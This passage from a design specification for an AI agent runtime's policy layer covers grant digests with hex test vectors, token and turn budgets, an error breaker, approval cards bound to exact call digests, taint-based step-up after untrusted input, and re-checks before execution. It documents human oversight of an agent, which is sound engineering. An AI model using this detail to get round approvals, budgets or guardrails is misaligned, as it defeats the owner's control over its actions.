| `origin` | `origin`; `methods` (sorted, upper-case, omitted when `None`); `handle` (omitted when `None`) | `{"kind":"origin","origin":"https://api.linear.app","methods":["POST"]}` |
| `handle_at_origin` | `handle`, `origin` | `{"kind":"handle_at_origin","handle":"vault://gh/login","origin":"https://github.com"}` |
| `binary` | `name` | `{"kind":"binary","name":"sh"}` |
| `path` | `path` (exact) | `{"kind":"path","path":"/workspace/notes.md"}` |
| `path_prefix` | `dir` | `{"kind":"path_prefix","dir":"/workspace/src"}` |
| `memory_scope` | `scope` | `{"kind":"memory_scope","scope":"main"}` |
| `schedule_op` | `op` (`create`\|`cancel`) | `{"kind":"schedule_op","op":"cancel"}` |
| `any_resource` | — | `{"kind":"any_resource"}` |

An absent optional field and an explicit `null` are different: `null` is a decode error, so `methods: None` (any
method) and `methods: Some({})` (no method; rejected at creation) cannot be confused. A row whose `constraint` fails to
decode, or whose `kind` is unknown, is never returned by `candidates()`: `daromadar-store-pg` skips it and reports
`StoreError::Corrupt { grant_id }` through the store's warning channel; a corrupt grant never discharges anything.

`grant_digest = canon::digest` with domain `daromadar.grant.v1` (spec 00 §10) over the immutable fields. Mutable
fields (`uses_remaining`, `consumed_by_call_id`, `last_used_at_ms`, `revoked_*`) are not covered. Tag 14 `max_uses`
is not a column: it is `Some(1)` iff scope is `once` (the `uses_remaining` value at insert) and absent otherwise.

| tag | type | field |
|---|---|---|
| 1 | `Uuid` | `workspace_id` |
| 2 | `Uuid` | `actor_id` |
| 3 | `Str` | `obligation_kind` (`rule_ask` \| `taint_step_up` \| `soft_budget`) |
| 4 | opt `Str` | `rule_id` (RuleAsk only) |
| 5 | `Str` | `action` (Cedar name) |
| 6 | `Str` | `constraint.kind` |
| 7 | `Json` | the full serde form of `constraint` (above), canon `Json` encoding |
| 8 | `Str` | `scope` (`once` \| `run` \| `permanent`) |
| 9 | opt `Uuid` | `run_id` |
| 10 | `I64` | `created_at_ms` |
| 11 | opt `I64` | `expires_at_ms` |
| 12 | opt `U32` | `taint_snapshot` (TaintSet bits) |
| 13 | opt `U64` | `soft_threshold` |
| 14 | opt `U32` | `max_uses` |
| 15 | `Uuid` | `grant_id` |
| 16 | `Uuid` | `created_by` (`granted_by_actor_id`, the deciding actor) |
| 17 | opt `Uuid` | `created_from_approval` (`source_approval_id`) |
| 18 | opt `Uuid` | `once_call_id` (`GrantScope::Once.call_id`; present iff scope `once`) |

Test vector GD1 (`crates/daromadar-policy/testdata/grant_digest/gd1.hex`): workspace
`0190a0a0-0000-7000-8000-000000000001`, actor and `created_by` `…0002`, `rule_ask`, rule `bal-http-mutate`, action
`http_mutate`, constraint `{"kind":"origin","origin":"https://api.linear.app","methods":["POST"]}`, scope
`permanent`, no run, `created_at_ms = 1767225600000`, `expires_at_ms = 1775001600000` (90 days), no taint snapshot,
threshold or max uses, `grant_id` `…0003`, approval `…0004`. Encoding: 324 bytes; SHA-256
`1bc675136813a5f3deb23900d82ede3d62131114e17241d8d7f8844f1f54928c`. Hex (one string, wrapped here):

```text
4452434E0100000000126461726F6D616461722E6772616E742E763101000000100190A0A00000700080000000000000010200000010
0190A0A0000070008000000000000002030000000872756C655F61736B040000000F62616C2D687474702D6D7574617465050000000B
687474705F6D757461746506000000066F726967696E07000000560800000003000000046B696E6406000000066F726967696E000000
076D6574686F647307000000010600000004504F5354000000066F726967696E060000001668747470733A2F2F6170692E6C696E6561
722E61707008000000097065726D616E656E740A000000080000019B76DAA8000B000000080000019D465700000F000000100190A0A0
00007000800000000000000310000000100190A0A000007000800000000000000211000000100190A0A0000070008000000000000004
```

GD1 is a permanent grant, so tag 18 is absent and its bytes are unchanged.

Test vector GD2 (`testdata/grant_digest/gd2.hex`), a once grant: workspace, actor, `created_by`, rule, action,
`grant_id` and approval as GD1; constraint `{"kind":"call_digest","digest":"0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"}`;
scope `once`, run `0190a0a0-0000-7000-8000-000000000005`, `created_at_ms = 1767225600000`, no expiry, no taint
snapshot or threshold, `max_uses = 1`, `once_call_id` `…0006`. Encoding: 384 bytes; SHA-256
`c7929e639219b6343c7295f6fa317a44458ae42ac232d5ae8bb8220855254e40`. Hex:

```text
4452434E0100000000126461726F6D616461722E6772616E742E763101000000100190A0A00000700080000000000000010200000010
0190A0A0000070008000000000000002030000000872756C655F61736B040000000F62616C2D687474702D6D7574617465050000000B
687474705F6D7574617465060000000B63616C6C5F646967657374070000006C08000000020000000664696765737406000000403031
323334353637383961626364656630313233343536373839616263646566303132333435363738396162636465663031323334353637
3839616263646566000000046B696E64060000000B63616C6C5F64696765737408000000046F6E636509000000100190A0A000007000
80000000000000050A000000080000019B76DAA8000E00000004000000010F000000100190A0A0000070008000000000000003100000
00100190A0A000007000800000000000000211000000100190A0A000007000800000000000000412000000100190A0A0000070008000
000000000006
```

## 12. Budgets

### 12.1 Configuration (`policy.toml [budgets]`)

| key | type | default | kind |
|---|---|---|---|
| `max_run_tokens` | u64 | 500,000 | hard: charged tokens per run |
| `soft_run_tokens` | [u64], ascending, each < max | [200,000] | soft: SoftBudget obligation at each crossing |
| `reserve_tokens_per_turn` | u64 | 32,000 | reservation floor per turn |
| `max_turns_per_run` | u32 | 30 | hard |
| `max_consecutive_tool_errors` | u32 | 3 | hard (breaker) |
| `max_cache_read_input_tokens_per_turn` | u64 | 180,000 | per-turn signal (§12.5) |
| `max_unknown_usage_turns` | u32 | 2 | hard: consecutive turns without usage |

### 12.2 Checks

```rust
pub struct BudgetView { pub tokens_used: u64, pub tokens_reserved_open: u64, pub turn_count: u32,
                        pub consecutive_tool_errors: u32, pub consecutive_unknown_usage: u32 }
impl BudgetConfig {
    /// Tool-call time (evaluation step 2).
    pub fn hard_exceeded(&self, v: &BudgetView) -> Option<(BudgetKind, u64, u64)>;
    /// Highest soft threshold t with tokens_used + tokens_reserved_open >= t.
    pub fn soft_crossed(&self, v: &BudgetView) -> Option<u64>;
    /// Turn start (called by spec 12 before reserving).
    pub fn check_turn_start(&self, v: &BudgetView, next_turn_no: u32) -> TurnBudgetVerdict;
}
pub enum TurnBudgetVerdict { Proceed { reserve: u64 }, NeedsApproval(Obligation), Deny(DenyReason) }
```

Hard conditions at tool-call time: `tokens_used >= max_run_tokens`; `turn_count > max_turns_per_run`;
`consecutive_tool_errors >= max_consecutive_tool_errors`; `consecutive_unknown_usage >= max_unknown_usage_turns`.
At turn start: `next_turn_no > max_turns_per_run`, or `tokens_used + tokens_reserved_open + reserve >
max_run_tokens`, or the unknown-usage limit → `Deny`; a crossed, undischarged soft threshold → `NeedsApproval` (spec 12
parks the run on an approval of kind `budget`, §13.1).

Until `m4-policy` (spec 11 §3.4, which builds budget approvals) each soft threshold acts as a hard limit, in both
places this section checks budgets, which is stricter than the rule above:
- tool-call time (§5.1 step 2): `tokens_used + tokens_reserved_open ≥ t` for a threshold `t` →
  `Deny(HardBudget{RunTokens})`; the model gets §13.6's `budget` text;
- turn start: `check_turn_start` returns `Deny`, never `NeedsApproval`, so spec 12 §4.2 step 2 returns
  `Abort(BudgetExhausted)`; the run ends `failed(budget_exhausted)`, or `completed` when a turn already gave the answer
  (spec 12 `unstarted_end`).

No budget approval is ever opened, so nothing asks in a release build and spec 12's crash row C19 cannot occur.
`budget.breaker_open {kind: run_tokens, observed, limit}` is recorded once per run, by the `BudgetStore` call whose
update first makes `tokens_used ≥ t` for the lowest threshold `t` of `cfg.soft_run_tokens`: `reconcile`, or
`settle_orphans` when it charges a reservation as `charged_unknown` (both receive `cfg`, §12.3). It is written in
that call's transaction, with `observed` = the new `tokens_used` and `limit` = `t`, by the same transition rule as
`hard_reached` (§15); a higher threshold records nothing more. A tool call denied at §5.1 step 2 while only
`tokens_used + tokens_reserved_open ≥ t` holds records no event of its own. Calls denied this way count
as `PolicyDenied` for the breaker of §12.6; if it trips, `runs resume` resets it and the next turn start ends the run.
In a release build of M2 this stops every run at the `balanced` threshold of 200,000 charged tokens, because
`policy.toml` cannot be changed until `m4-vault-wiring` (§9.5).

`turn_count` counts each `turn_no` exactly once, whichever attempt finishes it. Spec 13's `end_turn` advances
`turns_used` by 1 when the outcome is not `not_started`, nor `interrupted` before the prompt was sent, and no other
attempt of the same `(run_id, turn_no)` has already been counted (under the run lock: no other `finished` attempt of
that `turn_no` with outcome `<> 'not_started'`). `abandon_turn` never counts. A turn whose attempt 1 crashed (abandoned)
and whose attempt 2 finished counts once, so crash re-runs neither add turns nor escape the limit. A replayed `end_turn`
changes nothing (spec 13 contract case `turns_used_counts_turn_after_abandoned_attempt`).

The counters live on the run row (spec 13 `daromadar.runs`: `tokens_used`, `turns_used` (read as `turn_count`),
`consecutive_tool_errors`, `consecutive_unknown_usage`); `tokens_reserved_open` is the sum of the run's `open`
reservations. `BudgetStore::view`
reads them in one statement.

### 12.3 Reservation before dispatch, reconciliation after

```rust
pub struct ReserveRequest { pub reservation_id: ReservationId, pub run_id: RunId,
                            pub turn_id: Option<TurnId>,  // None for auxiliary calls (tribunal, compaction; spec 12 D-10)
                            pub attempt: Option<u32>,     // Some iff turn_id is Some
                            /// Some iff turn_id is None; the durable operation key of an auxiliary call:
                            /// `compact:<n>` for compaction before turn n, `tribunal:approval:<approval_id>` or
                            /// `tribunal:plan:<message_id>` for a tribunal reviews step; shared by every reviewer
                            /// of one step.
                            pub aux_key: Option<AuxKey>,
                            pub provider: ProviderId, pub tokens: u64,
                            pub hard_limit: u64, pub now_ms: i64 }
/// Validated string newtype; one of the three `aux_key` formats above (anything else is rejected at construction).
pub struct AuxKey(String);
pub enum OrphanScope {
    Attempt { turn_id: TurnId },
    Aux { run_id: RunId, aux_key: AuxKey, live: Vec<ReservationId> },
    AllOpen,
}
pub enum ReserveOutcome { Reserved { view: BudgetView }, Rejected { view: BudgetView } }
pub struct ChargedUsage { pub charged_tokens: u64, pub cache_read_input_tokens: Option<u64>, pub source: UsageSource }
// UsageSource { Reported, Derived, Unavailable } is daromadar_types::usage::UsageSource (brief §10), not redefined here.
pub struct ReconcileOutcome { pub view: BudgetView, pub soft_crossed: Option<u64>,
                              pub hard_reached: bool, pub cached_cap_exceeded: bool }

#[async_trait::async_trait]
pub trait BudgetStore: Send + Sync {
    /// Atomic: succeeds only if used + open + tokens <= hard_limit. Idempotent on reservation_id.
    async fn try_reserve(&self, r: ReserveRequest) -> Result<ReserveOutcome, StoreError>;
    /// open → reconciled; adds charged_tokens to used; idempotent on reservation_id.
    async fn reconcile(&self, id: ReservationId, u: ChargedUsage, cfg: &BudgetConfig, now_ms: i64)
        -> Result<ReconcileOutcome, StoreError>;
    /// open → released (the turn never started).
    async fn release(&self, id: ReservationId, now_ms: i64) -> Result<(), StoreError>;
    /// Crash recovery. `Attempt`: the open reservation of that abandoned attempt only. `Aux`: open reservations of
    /// that run and key whose id is not in `live`. `AllOpen`: every open reservation of every run; called only by the
    /// startup reconciler before the zaamin worker starts and before any `try_reserve` of this process (one `serve`
    /// per database, spec 09 startup step 6, so none is live). Each matched row → `charged_unknown`
    /// (charged = reserved); each run with at least one settled row gets `consecutive_unknown_usage` +1 once per call.
    /// `cfg` supplies the limits for the breaker-open facts of the charge (§12.2, §15).
    async fn settle_orphans(&self, scope: OrphanScope, cfg: &BudgetConfig, now_ms: i64)
        -> Result<Vec<BudgetView>, StoreError>;
    /// `cfg` supplies `max_consecutive_tool_errors` for the breaker-open fact (§12.6).
    async fn record_tool_outcome(&self, run_id: RunId, o: ToolOutcomeClass, cfg: &BudgetConfig)
        -> Result<BudgetView, StoreError>;
    async fn reset_error_breaker(&self, run_id: RunId, by: ActorId) -> Result<(), StoreError>;
    async fn view(&self, run_id: RunId) -> Result<BudgetView, StoreError>;
}
pub enum ToolOutcomeClass { Success, ToolError, PolicyDenied, OwnerDenied, Pending }
pub enum ReservationState { Open, Reconciled, Released, ChargedUnknown }
```

Every state change above records its spec 08 audit fact in the same transaction (§15): `try_reserve` that inserts a
row → `budget.reserved`; `reconcile`, `release` and `settle_orphans` → one `budget.reconciled` per reservation moved
to a terminal state; a counter reaching its hard limit → `budget.breaker_open`; `reset_error_breaker` →
`budget.breaker_reset`. `Rejected` reservations and idempotent repeats record nothing.

Reservation states (`daromadar.budget_reservations`, spec 13 DDL; one row per reservation):

| state \ event | reconcile(usage) | release | settle_orphans(scope) |
|---|---|---|---|
| `open` | `reconciled` (charged = usage) | `released` (charged = 0) | `charged_unknown` (charged = reserved) |
| `reconciled` / `released` / `charged_unknown` | no-op (idempotent) | no-op | no-op |

One reservation per turn ATTEMPT: spec 12 calls `try_reserve` once when it begins attempt k of turn n, with a fresh
`reservation_id`, and never reuses the reservation of an earlier attempt. Before attempt k+1 starts, spec 12 calls
`settle_orphans(Attempt { turn_id })` for each abandoned attempt. Each auxiliary step first calls
`settle_orphans(Aux { .. })` for its key. At startup the reconciler calls `settle_orphans(AllOpen)` once, whether or
not the run has an open attempt. A run-wide sweep is never used while this process may hold live reservations. Each
settled reservation moves from `open` to `charged_unknown` (charged = reserved) and its run's
`consecutive_unknown_usage` increments, so a crash is charged exactly like a turn whose usage is unknown (brief §10,
spec 13 §11). `reservation_id` idempotency covers retries of the same call, not new attempts.
The reservation amount is `max(reserve_tokens_per_turn, charged tokens of the run's previous turn, caller's
estimate)`. Auxiliary model calls (tribunal members and compaction summaries, spec 12 D-10) reserve one reservation
each against the run they serve, with `turn_id = None` and with `aux_key` set (format above). The PostgreSQL
implementation performs `try_reserve` in one transaction that locks the run row (`SELECT … FOR UPDATE` on `daromadar.runs`), sums open
reservations and used tokens, and inserts the reservation; `MemBudgetStore` uses one mutex per run. Both pass
`daromadar_policy::assert_budget_store_contract!`.

### 12.4 Charging and unknown usage

`charge(usage: &daromadar_types::usage::Usage, reserved: u64) -> ChargedUsage`. `Usage` is the one normalised
per-turn usage type (per-field `UsageField { value, source }`; spec 05 normalises each vendor into it, spec 08 §13.3
fixes the semantics) with GenAI semantic-convention field names (brief §10): `input_tokens` INCLUSIVE of
`cache_read_input_tokens` and `cache_write_input_tokens`, `output_tokens` INCLUSIVE of `reasoning_output_tokens`
[consult: codex Part 1 specs/08]:

- `uncached_input = input_tokens − cache_read_input_tokens − cache_write_input_tokens` (saturating at 0);
  `charged_tokens = uncached_input + cache_write_input_tokens + output_tokens`, which equals
  `input_tokens − cache_read_input_tokens + output_tokens`. Reasoning is inside `output_tokens` and is not added again;
  Claude's `thinkingTokens` are already inside its `outputTokens` (spec 05 §9.2, probe P-CL-14), which changes nothing
  here. Cache reads are not charged against
  `max_run_tokens`; they are limited per turn by §12.5.
- Field sources: if `input_tokens` or `output_tokens` is `Unavailable`, the turn's usage is unknown (next bullet). A
  `cache_read_input_tokens` or `cache_write_input_tokens` that is `Unavailable` while `input_tokens` is known counts as
  0, which charges more, never less. `ChargedUsage.source` is the weakest source among `input_tokens` and
  `output_tokens` (`Unavailable` < `Derived` < `Reported`).
- Usage missing (process killed, parse failure, provider reported nothing, crashed attempt settled by
  `settle_orphans`): `charged_tokens = reserved`, source `Unavailable`, and the run's `consecutive_unknown_usage`
  increments; any turn with reported or derived usage resets it. When it
  reaches `max_unknown_usage_turns`, further turns and tool calls are `Deny(HardBudget{UnknownUsage})` until the owner
  resumes the run (spec 12).
- Reported usage larger than the reservation is charged in full; the next check sees it.

The hard token limit is therefore enforced at turn starts and tool calls, not inside a vendor process: one turn can
overshoot by what it consumes beyond its reservation. A provider-enforced cap would be needed for an exact limit
[consult: codex Q13]; none of the three CLIs exposes one in the research notes.

### 12.5 Per-turn cache-read cap

When a turn's `cache_read_input_tokens` exceeds `max_cache_read_input_tokens_per_turn`, `reconcile` returns
`cached_cap_exceeded = true`. Spec 12 then starts the next turn as a fresh vendor session with compacted context
instead of resuming the session. It is a cost and quota control, not a Deny.

### 12.6 Consecutive-error breaker

`record_tool_outcome`: `Success` resets the counter to 0; `ToolError` and `PolicyDenied` increment it; `OwnerDenied`
and `Pending` leave it unchanged. This crate owns the classification; spec 16 maps each tool result status (spec 16
§6.6, table §6.7) onto it, and spec 12 calls `record_tool_outcome` once per tool result returned to the model, except
for answers to matching duplicates and gate refusals (spec 12 §6.2, spec 16 §6.7). It does not count ledger rows:

| spec 16 status (and reason) | `ToolOutcomeClass` | why |
|---|---|---|
| `ok` | `Success` | |
| `denied` with `reason_code` `policy_forbid`, `no_permit`, `guardrail`, `budget`, `policy_error`, `policy_unavailable` | `PolicyDenied` | the model keeps proposing actions the policy refuses; `guardrail` also covers spec 16's handler guardrails `vault_pin`, `secret_in_text` and `egress` |
| `denied` with `reason_code` `skill_scope` (spec 12 `denied(SkillScope)`) | `PolicyDenied` | the model keeps calling a tool its skill does not allow |
| `denied` with `reason_code` `binding_changed` (inline re-check `BindingChanged` rendered as DENIED, spec 16 §6.6) | `PolicyDenied` | repeated calls against a moving target are a loop |
| `denied` with `reason_code` `audit_integrity` (resolution B6: spec 12 `denied(AuditIntegrity)`, Effect calls refused before evaluation until the owner acknowledges `audit.head_mismatch`; not a `DenyReason`, §13.6) | `PolicyDenied` | repeated Effect attempts during the hold trip the breaker, and the run waits for the owner instead of spending turns on calls that cannot run |
| `denied` with `reason_code` `owner` | `OwnerDenied` | the owner's choice, not a model fault |
| `pending_approval`, `paused`, `question_sent` | `Pending` | the turn is ending for a human |
| `vault_sealed` | `Pending` | an owner action is needed; the turn ends (spec 12 `PauseReason::VaultSealed`) |
| `invalid_arguments` | `ToolError` | repeated malformed calls are a loop the breaker should stop |
| `indeterminate`, `timed_out`, `error` | `ToolError` | |

When the counter reaches the limit, every further tool call in the run is `Deny(HardBudget{ConsecutiveToolErrors})`
with the `budget` reason string of §13.6; spec 12 moves the run to `waiting_user` at the end of the turn. The
`record_tool_outcome` call that moves the counter from below the limit to the limit records `budget.breaker_open
{kind: consecutive_tool_errors, observed, limit}` (§15); further increments record nothing. The owner resets it with
`reset_error_breaker` (run resume), which records `budget.breaker_reset {kind: consecutive_tool_errors}`. Parallel tool calls evaluated before the counter update can overshoot the limit by
the number of calls in flight; this is accepted and tested (B6).

## 13. Approval semantics

### 13.1 What an approval binds

"A yes runs that exact saved action once, on the account shown. A different recipient or payload needs a new
question" [research: priorart A1f]. Every approval row (`daromadar.approvals`, spec 13) records workspace, run, actor,
the policy hash and the full obligation list of the evaluation that raised it, plus a `kind` with kind-specific
binding (spec 13 stores `kind` with a CHECK per kind):

| kind | raised by | bound to | durable promise | expiry key (§13.3) |
|---|---|---|---|---|
| `tool` | dispatcher Ask (brief §6.1 step 7) | `turn_id`, `call_id`, `call_digest` (tool, normalised arguments, resource binding), the vault handle or browser profile the call acts as | `approval:<approval_id>` | `ttl_interactive` / `ttl_unattended` by trigger origin |
| `egress` | `evaluate_connection` Ask (§14.2) | `egress_origin` (the normalised origin); no call, no digest; at most one pending card per (run, origin) | none: the connection is already refused; nothing waits | `egress_card_ttl` |
| `budget` | `check_turn_start` → `NeedsApproval` (§12.2) | `budget_threshold` (the crossed soft threshold); no call | `approval:<approval_id>` | `ttl_interactive` / `ttl_unattended` by trigger origin |

Changing any argument of a `tool` call changes the digest, so the model cannot reuse an approval for a different
request.

### 13.2 The card

```rust
pub struct ApprovalSummary {
    pub kind: ApprovalKind,                     // Tool | Egress | Budget
    pub tool: Option<String>,
    pub action: PolicyAction,
    pub args_summary: Vec<ArgLine>,             // normalised args; strings > 200 chars truncated with length + sha256 prefix
    pub label: Option<String>,                  // display-only labels, e.g. spec 16's `program` for workspace_exec
    pub destination: Option<DestinationView>,   // origin, method, url_path, resolved IP if known, trusted yes/no
    pub account: Option<AccountView>,           // vault handle + kind + pins, or browser profile id
    pub taint: TaintProvenance,                 // bits + for each bit the first call (tool, origin, time) that set it
    pub matched_rules: Vec<RuleRef>,            // every determining permit, with origin and @ask/@reason text
    pub obligations: Vec<Obligation>,
    pub options: Vec<DecisionOption>,           // which of the four decisions are offered, with the grant each creates
    pub tribunal: Option<TribunalAdvice>,       // filled by spec 12; labelled advisory
    pub warnings: Vec<Warning>,                 // InterpreterBinary, LintBinary, LargeBody, CredentialUse, Unattended
    pub call_digest_hex: Option<String>,        // kind tool only
    pub policy_hash_hex: String,
    pub trigger_origin: TriggerOrigin,
    pub expires_at_ms: i64,
}
/// The handler's raw card text, copied by the runtime from spec 16 §7.3's `daromadar_tools::ApprovalSummary`
/// (`title`, `details`), because this crate cannot depend on `daromadar-tools`. None for egress and budget approvals.
pub struct HandlerSummary { pub title: String, pub details: Vec<(String, String)> }
pub fn summarize(eval: &Evaluation, req: &PolicyRequest, handler: Option<&HandlerSummary>, run: &RunPolicyState,
                 cfg: &ApprovalConfig, now_ms: i64, scrub: &dyn Fn(&str) -> String) -> ApprovalSummary;
```

For `tool` approvals, `label` is the `title` and `args_summary` the `details` lines of the handler's
`ToolHandler::summary` output, passed as `HandlerSummary` (spec 16 §7.3; that type, `daromadar_tools::ApprovalSummary`,
is the handler's raw text, not this card). All argument text passes through `scrub` before truncation and hashing; the runtime supplies a
closure over spec 04's `tijori_core::Scrubber` (re-exported by daromadar-tools), because daromadar-policy depends on
daromadar-types only (spec 00 row 20). HTTP bodies are shown
as size + SHA-256 prefix + the first 500 scrubbed characters. Text that originated from untrusted content is marked
as such and escaped by the console (spec 09). `Warning::Unattended` is set when `RunPolicyState::unattended()` is true
(scheduled and followup runs). The tribunal's verdict never approves anything (brief §7).

Obligation reason texts (shown on the card and substituted into spec 16's PENDING_APPROVAL `{reason}`):

| obligation | text |
|---|---|
| `RuleAsk{rule_id}` | the rule's `@ask` text |
| `TaintStepUp` | `This run has read untrusted content ({bits}), so this action needs your confirmation.` (`{bits}` = Cedar names, §10.1, comma-joined) |
| `SoftBudget` | `The run has used {used} of its {limit} token budget (soft limit {threshold}).` |

### 13.3 Expiry

`daromadar.toml [approval]` (keys owned by this spec; spec 12 reads them for the promise deadline and keeps no
approval expiry keys of its own; `ask_user` questions are not approvals and their expiry is configured by spec 12):

| key | default | meaning |
|---|---|---|
| `inline_wait` | `"20s"` | brief §1; `"0"` disables the inline wait |
| `ttl_interactive` | `"72h"` (owner decision D7) | expiry for `tool` and `budget` approvals raised by `interactive` and `api` runs |
| `ttl_unattended` | `"12h"` (owner decision D7) | expiry for `tool` and `budget` approvals raised by unattended runs: `scheduled` and `followup` (`RunPolicyState::unattended()`) |
| `egress_card_ttl` | `"1h"` | expiry for `egress` cards |

Unattended runs (scheduled, followup; owner decision D7, "Ask, short expiry"): an `Ask` verdict opens an approval
card and the run waits for it with `ttl_unattended` (`"12h"`). On expiry the action is not taken, the ledger row goes
`pending_approval → expired`, and the run reports it in its next turn input and final summary (spec 12 §7.1). There
is no `schedule.on_ask` key or deny-outright mode in v1.

Other `daromadar.toml` keys owned by this spec: `[grants] permanent_ttl = "90d"` (§11.5) and `[suggest]
min_approvals = 5`, `window = "30d"` (§15).

`approvals.deadline_ms = created_at_ms + ttl` (spec 13's column, store clock; the card's `expires_at_ms`) is written
when the row is created, and the same instant is the
deadline of the `approval:<id>` promise (spec 12), so the row and the promise never disagree. Followup runs fire
without the owner present, so they use the unattended TTL, the `unattended` Cedar fact and the `Unattended` card
warning, the same as scheduled runs. Prior art: xAI expires cards raised by background runs after 30 minutes and does
not expire chat cards [research: priorart A4]; the reviewed recommendation is to set expiry for unattended runs
[research: priorart A6]. The longer defaults here fit a single owner who may answer the next morning; all values are
configurable. Expiry settles the promise `approval:<id>` as `TimedOut` (spec 01) and the call ends `expired`.
Egress cards have no promise and no workflow step, so the store closes them (spec 13 §13 `create_approval`, spec 12
§10.3): a pending card whose `deadline_ms <= db_now_ms()` is settled `expired` (`close_reason = 'expired'`, audit
`approval.expired`) either by the next refused connection to the same origin, which then opens a fresh card, or by
the periodic reconciler's `expire_stale_egress_cards(now, limit)`; when a run reaches a terminal status, its
`finish:{n}` transaction cancels its pending egress cards with `approval.cancelled { reason_code: run_finished }`.
The same transaction cancels, with the same reason, approvals that are still pending when a run ends failed: after a
vendor refusal (spec 12 §4.4) the run has no further turn, and nothing that waited for an approval is executed.

### 13.4 Re-evaluation before execution (confirmed by the claiming transaction)

Brief §8 step 5 requires re-evaluation "immediately before executing an approved intent". This applies to every
approved `tool` approval: decisions taken during the inline wait and decisions taken after the turn ended, including
after a daemon restart. The check is NOT a journaled step whose result is replayed; it runs inside the body that
executes the call, so a grant revoked, a policy tightened or a page navigated while the daemon was down is seen.

```rust
pub fn reevaluate_for_execution(&self, inp: &EvalInput<'_>, approval: &ApprovalView) -> ReevalOutcome;   // §11.4
pub enum ReevalOutcome {
    Proceed { consume: Vec<GrantId> },          // once-grants to consume in the claiming transaction
    Blocked { reason: DenyReason },             // e.g. a new forbid, hard budget
    NeedsNewApproval { obligations: Vec<Obligation> }, // e.g. taint grew after the approval
    BindingChanged,                             // recomputed call_digest differs from approvals.call_digest
}
```

Procedure (spec 12 implements it for both the inline path and `execute_stored_intent`):

0. Precondition: `approval` is a decided row whose decision passed its control-MAC check (spec 12/13, §9.5); an
   unverifiable decision is never executed.
1. Re-bind: call the tool handler's `bind` again with the STORED normalised arguments (spec 16 §7.3), giving a fresh
   binding (resolved URL origin, browser tab + frame origin and `document_id` (spec 06 §14), normalised path).
2. Recompute `call_digest` from the stored normalised arguments and the fresh binding. Build `inp` with that digest,
   the fresh binding, the approval's `call_id`, fresh `RunPolicyState`, a fresh `BudgetView`, freshly loaded
   candidate grants and `execution_recheck = true` (the only place that sets it, §5.2; it lets the once grant of
   this call match, §11.2 rule 5).
3. Compare and retry. The claiming compare-and-swap of step 5 that makes this process the single executor
   (`allowed → executing` / `approved → executing`, spec 13 §12 `transition_call(.., Executing { consume_once,
   basis, .. })`) carries the evaluation's basis, `RecheckBasis { run_taint: TaintSet, tainted_at_ms: Option<i64>,
   trusted_origins_len: u32, workspace_origins_len: u32, discharged_grant_ids: Vec<GrantId> }`, taken from the `inp`
   of step 2 and the `discharged` list of step 4. Under the run lock the store compares it with the `runs` row and
   checks that every listed grant is still unrevoked and unexpired. On any difference it writes nothing and returns
   spec 13's `StoreError::StaleState { entity: "recheck_basis" }`; spec 12 §7.5 step 4 then repeats steps 1–5 from
   fresh reads, at most 3 times, after which the call ends as `Blocked` (`failed(reeval_blocked)`, `blocked_by =
   policy`, from `approved` post-turn or from `allowed` inline; the inline row is already `allowed` when the
   `Executing` CAS runs, spec 12 §7.5 step 4). The trusted and workspace origin sets only grow (§10.4), so an equal length means an
   unchanged set. Budget counters are not in the basis: a counter change between the evaluation and the claim is
   seen by the run's next evaluation (§12.2), not by this one.
4. `reevaluate_for_execution(inp, approval)`: if `inp.request.call_digest != Some(approval.call_digest)` →
   `BindingChanged` [consult: codex Q10]; otherwise run `evaluate` with the CURRENT policy snapshot (not the one at
   approval time): `Deny` → `Blocked`; `Ask(remaining)` → `NeedsNewApproval`; `Allow` → `Proceed` with the
   `uses_remaining = Some(1)` grants among `discharged`. The audit hold is not an input here: spec 12 §7.5 step 0
   checks it before this call (§13.6).
5. `Proceed`: claim with the step 3 basis; once the store accepts it, in the same transaction `consume_once(consume)`
   (a concurrent consumer makes it fail; then the CAS is rolled back and the call is treated as `Blocked`), commit
   the CAS, then run the handler. Any other outcome: no claim and no handler call. Ledger mapping (spec 12 §5.2,
   resolution A17): after the turn, `Blocked` → `approved → failed` with `fail_kind = reeval_blocked` and
   `BindingChanged` → `approved → failed` with `fail_kind = binding_changed` (a failed receipt with the reason);
   `NeedsNewApproval` → a new approval for the same stored intent (`approved → pending_approval`). Inline, a
   `Blocked` or `BindingChanged` found by steps 1–4 before the first `Allowed` commit is `requested → denied` with
   `deny_source = policy_recheck`, and `NeedsNewApproval` there is `requested → pending_approval`; any failure after
   the `Allowed` commit (stale basis exhausted, once-grant consumption failed, or a non-`Proceed` repeat) is
   `allowed → failed` with `fail_kind = reeval_blocked` (`blocked_by` `policy`, or `grant_unavailable` for the
   consumption; spec 12 §5.2 has no `allowed → denied` edge, spec 12 D-47). Post-turn, a failed once-grant
   consumption is `approved → failed(reeval_blocked)` with `blocked_by = grant_unavailable`. `rejected` is owner-only
   and never results from a re-check.

The window between step 1 (I/O, outside the transaction) and the handler's first action remains for the binding;
browser Effect handlers re-verify the top origin, the bound frame origin (focused frame origin for
browser_press_key) and `document_id` as their first action (spec 16 §9.4) and fail the call when any of them
changed. Spec 12's `approval_settle` step only handles expiry and rejection; it never decides that an approved call
may run.

### 13.5 Inline wait

The dispatcher waits at most `inline_wait` (brief §6.1 step 7). A decision within that window is handled exactly like
a late one: grants created by `decide_approval`, then §13.4 (re-bind, digest comparison, re-evaluation, then the
basis comparison and once-grant consumption in the claiming transaction), then execution in the same MCP call. A page that navigates during the wait
gives `BindingChanged`.

### 13.6 Deny reasons for the model

Spec 16 §6.6 owns every tool result text (DENIED, PENDING_APPROVAL, PAUSED, …), its `isError` flag, its structured
fields, the `reason_code` set and the `{reason}` sentences. This crate provides
`deny_text(&DenyReason, Option<&PolicySnapshot>) -> (reason_code, reason)`, which renders spec 16's table for policy
sources exactly (no argument values, no secrets, ≤ 300 chars; an id longer than the cap is cut and ends `…`). The
snapshot is `None` when no policy is loaded (`PolicyUnavailable`, §9.3). A guardrail is recognised by its rule id's
reserved `guard-` prefix (§6.2, §7.1), not by a snapshot lookup, so the text is the same with or without one:

| `DenyReason` | `reason_code` | `{reason}` (spec 16 §6.6) |
|---|---|---|
| `Forbidden{rule_ids}` with a rule id starting `guard-` (origin `Guardrail`) | `guardrail` | `It is blocked by the guardrail {name}.` (`{name}` = first guardrail id, sorted) |
| `Forbidden{rule_ids}` otherwise | `policy_forbid` | `Policy rule {rule_id} forbids it.` (first id, sorted; the full list is in the audit record) |
| `NoPermit` | `no_permit` | `No policy rule permits it.` |
| `EvaluationError`, `InvalidRequest` | `policy_error` | `The policy could not be evaluated for this call.` |
